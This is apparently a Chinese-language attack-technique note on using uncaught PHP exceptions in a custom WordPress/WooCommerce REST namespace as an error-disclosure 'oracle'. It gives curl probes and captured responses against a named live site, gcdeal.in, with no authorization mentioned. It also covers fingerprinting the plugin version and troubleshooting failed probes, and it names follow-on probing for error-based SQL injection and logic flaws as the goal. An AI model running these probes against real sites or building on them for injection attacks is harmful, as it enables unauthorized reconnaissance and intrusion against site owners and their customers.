# WordPress 自研 REST 命名空间未捕获 PHP 异常 + display_errors：500 回显错误原文（报错 oracle）

## 原理与前提
- 目标 WordPress 注册了自研 REST 命名空间（本例 `1cc/v1`，后端为 WooCommerce/Razorpay 1cc 插件栈，fetch-cart 响应自报 integration_version=4.8.8）。
- 插件回调内直接调用 WooCommerce 对象/数组函数且未 try/catch；站点 display_errors 生效，PHP 错误原文被拼进 REST JSON `message` 字段随 HTTP 500 回显。
- 前提：路由匿名可达，无需 Cookie/Token/登录态。

## 请求/命令（本靶标实测原样）
# ① 空 body 打自研接口 → 500 + PHP 错误原文（主判据）
$ curl -sk -X POST -H 'Content-Type: application/x-www-form-urlencoded' --data '{}' https://gcdeal.in/wp-json/1cc/v1/order/create
[code=500 size=111] {"message":"woocommerce server error : array_filter(): Argument #1 ($array) must be of type array, null given"}

# ② 第二个接口同样回显内部调用细节 → 证明是站级 display_errors 配置而非单点问题
$ curl -sk -X POST --data 'email=probe@example.com' https://gcdeal.in/wp-json/1cc/v1/abandoned-cart
[code=500 size=94] {"message":"woocommerce server error : Call to a member function get_billing_email() on null"}

# 原始请求形态
POST /wp-json/1cc/v1/order/create HTTP/1.1
Host: gcdeal.in
Content-Type: application/x-www-form-urlencoded
Content-Length: 2

{}

## 阴性对照（必做）
# 同命名空间的正常接口返回 200 业务 JSON，排除 WAF 统一伪 500 的可能
$ curl -sk -X POST --data '{}' https://gcdeal.in/wp-json/1cc/v1/cart/fetch-cart
[code=200] {"cart":{"line_items":null,...},"_":{"integration":"woocommerce","integration_version":"4.8.8"...}}

## 判据
- HTTP 500 且 JSON `message` 含 PHP 错误原文（函数名/参数类型约束/调用语义，如 `array_filter(): Argument #1 ($array) must be of type array, null given`、`Call to a member function get_billing_email() on null`）→ 异常外泄成立。
- 三层定性：① 单接口 500+原文 = 该接口未捕获异常；② 多接口同样回显 = 站级 display_errors；③ 正常接口 200 = 排除统一拦截页伪 500。

## 用途
- 报错 oracle：后续探测报错型 SQL 注入、类型混淆、逻辑漏洞时，用错误回显区分「参数到达后端代码并触发异常」与「被前置拦截/路由不存在」。
- 指纹：message 前缀 `woocommerce server error :` + `_` 元数据里的 integration/integration_version 直接给出插件栈与版本。

## 失败时的常见原因
- 404 → 命名空间/路由名不对：先 `curl -sk https://TARGET/wp-json` 看 `namespaces`，再进对应命名空间看 routes。
- 500 但 message 是通用 `internal_server_error`、无 PHP 细节 → 目标 display_errors 已关（WP_DEBUG 关），本手法不适用。
- 403/统一拦截页 → WAF 前置；若对照接口也 403 则无法用本条判据，降级为仅指纹收集。